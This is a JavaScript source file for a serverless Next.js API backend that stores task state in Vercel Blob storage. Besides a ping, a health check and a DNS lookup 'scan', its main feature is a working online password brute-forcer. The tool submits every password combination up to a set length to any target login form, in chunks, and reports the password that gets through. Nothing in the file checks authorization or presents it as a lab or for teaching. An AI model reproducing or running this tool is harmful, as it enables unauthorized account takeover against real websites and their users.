// pages/api/[...path].js
import { put, get, del, list } from '@vercel/blob';

// Helper: generate a unique task ID
function generateId(prefix) {
  return `${prefix}_${Date.now()}_${Math.random().toString(36).slice(2,7)}`;
}

// Helper: get a task from blob storage
async function getTask(taskId) {
  try {
    const { data } = await get(taskId);
    return data ? JSON.parse(data) : null;
  } catch {
    return null;
  }
}

// Helper: save a task
async function saveTask(taskId, data) {
  await put(taskId, JSON.stringify(data), { access: 'public' });
}

// Helper: delete a task
async function deleteTask(taskId) {
  await del(taskId);
}

// ---------- Brute‑force internals ----------
function* generatePasswords(charset, length) {
  if (length === 0) yield '';
  else {
    for (let ch of charset) {
      for (let rest of generatePasswords(charset, length - 1)) {
        yield ch + rest;
      }
    }
  }
}

async function attemptLogin(target, username, userField, passField, password) {
  const data = {};
  data[userField] = username;
  data[passField] = password;
  try {
    const resp = await fetch(target, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams(data),
    });
    const text = await resp.text();
    return !(text.toLowerCase().includes('login') || text.toLowerCase().includes('password'));
  } catch {
    return false;
  }
}

export async function processChunk(target, username, userField, passField, charset, length, startIdx, chunkSize) {
  let idx = 0;
  let found = null;
  let processed = 0;
  for (let pwd of generatePasswords(charset, length)) {
    if (idx >= startIdx && idx < startIdx + chunkSize) {
      processed++;
      const success = await attemptLogin(target, username, userField, passField, pwd);
      if (success) {
        found = pwd;
        break;
      }
    }
    idx++;
    if (found || idx >= startIdx + chunkSize) break;
  }
  return { found, processed, nextStart: startIdx + processed };
}

function totalCombinations(charset, maxLength) {
  let total = 0;
  for (let len = 1; len <= maxLength; len++) {
    total += Math.pow(charset.length, len);
  }
  return total;
}

// ---------- Main handler ----------
export default async function handler(req, res) {
  const { path } = req.query;
  if (!path || !Array.isArray(path)) {
    return res.status(404).json({ error: 'Not found' });
  }

  const fullPath = path.join('/');

  // --- PING ---
  if (fullPath === 'ping' && req.method === 'GET') {
    return res.status(200).json({
      status: 'pong',
      timestamp: new Date().toISOString(),
      latency: 0,
    });
  }

  // --- SCAN START ---
  if (fullPath === 'scan/start' && req.method === 'POST') {
    const { target } = req.body;
    if (!target) return res.status(400).json({ error: 'Missing target' });
    const taskId = generateId('scan');
    await saveTask(`scan:${taskId}`, { target, status: 'pending', result: null });
    // Do a quick DNS lookup (synchronous for demo)
    try {
      const dns = require('dns');
      const { promisify } = require('util');
      const resolve = promisify(dns.resolve);
      const ips = await resolve(target);
      const result = { ips };
      await saveTask(`scan:${taskId}`, { target, status: 'completed', result });
    } catch (err) {
      await saveTask(`scan:${taskId}`, { target, status: 'failed', result: { error: err.message } });
    }
    return res.status(200).json({ taskId });
  }

  // --- SCAN STATUS ---
  if (fullPath === 'scan/status' && req.method === 'GET') {
    const { taskId } = req.query;
    if (!taskId) return res.status(400).json({ error: 'Missing taskId' });
    const data = await getTask(`scan:${taskId}`);
    if (!data) return res.status(404).json({ error: 'Task not found' });
    return res.status(200).json(data);
  }

  // --- BRUTEFORCE START ---
  if (fullPath === 'bruteforce/start' && req.method === 'POST') {
    const { target, username, usernameField, passwordField, maxLength, charset } = req.body;
    if (!target || !username) {
      return res.status(400).json({ error: 'Missing target or username' });
    }
    const taskId = generateId('bf');
    const total = totalCombinations(charset || 'abcdefghijklmnopqrstuvwxyz0123456789', maxLength || 4);
    const task = {
      target,
      username,
      usernameField: usernameField || 'email',
      passwordField: passwordField || 'password',
      maxLength: maxLength || 4,
      charset: charset || 'abcdefghijklmnopqrstuvwxyz0123456789',
      status: 'pending',
      total,
      processed: 0,
      found: null,
      currentLength: 1,
      currentStart: 0,
      chunkSize: 20,
    };
    await saveTask(`bf:${taskId}`, task);
    return res.status(200).json({ taskId });
  }

  // --- BRUTEFORCE WORK ---
  if (fullPath === 'bruteforce/work' && req.method === 'GET') {
    const { taskId } = req.query;
    if (!taskId) return res.status(400).json({ error: 'Missing taskId' });
    let task = await getTask(`bf:${taskId}`);
    if (!task) return res.status(404).json({ error: 'Task not found' });

    if (task.status === 'completed' || task.status === 'failed') {
      return res.status(200).json({ done: true, found: task.found });
    }

    if (task.processed >= task.total) {
      task.status = 'completed';
      await saveTask(`bf:${taskId}`, task);
      return res.status(200).json({ done: true, found: task.found });
    }

    const { target, username, usernameField, passwordField, charset, currentLength, currentStart, chunkSize } = task;
    const result = await processChunk(
      target, username, usernameField, passwordField,
      charset, currentLength, currentStart, chunkSize
    );

    task.processed += result.processed;
    task.currentStart = result.nextStart;

    if (result.found) {
      task.found = result.found;
      task.status = 'completed';
      await saveTask(`bf:${taskId}`, task);
      return res.status(200).json({ done: true, found: task.found });
    }

    // If we exhausted this length, move to next
    const totalForLength = Math.pow(charset.length, currentLength);
    if (task.currentStart >= totalForLength) {
      task.currentLength += 1;
      task.currentStart = 0;
      if (task.currentLength > task.maxLength) {
        task.status = 'completed';
        await saveTask(`bf:${taskId}`, task);
        return res.status(200).json({ done: true, found: null });
      }
    }

    await saveTask(`bf:${taskId}`, task);
    return res.status(200).json({ done: false, processed: task.processed, total: task.total });
  }

  // --- BRUTEFORCE STATUS ---
  if (fullPath === 'bruteforce/status' && req.method === 'GET') {
    const { taskId } = req.query;
    if (!taskId) return res.status(400).json({ error: 'Missing taskId' });
    const data = await getTask(`bf:${taskId}`);
    if (!data) return res.status(404).json({ error: 'Task not found' });
    const { status, processed, total, found } = data;
    return res.status(200).json({ status, processed, total, found });
  }

  // --- HEALTH ---
  if (fullPath === 'health' && req.method === 'GET') {
    try {
      // Just check if we can list blobs (or ping)
      await list({ prefix: 'health' });
      return res.status(200).json({ status: 'ok', blob: 'connected' });
    } catch (err) {
      return res.status(500).json({ status: 'error', error: err.message });
    }
  }

  // Fallback
  res.status(404).json({ error: 'Not found' });
}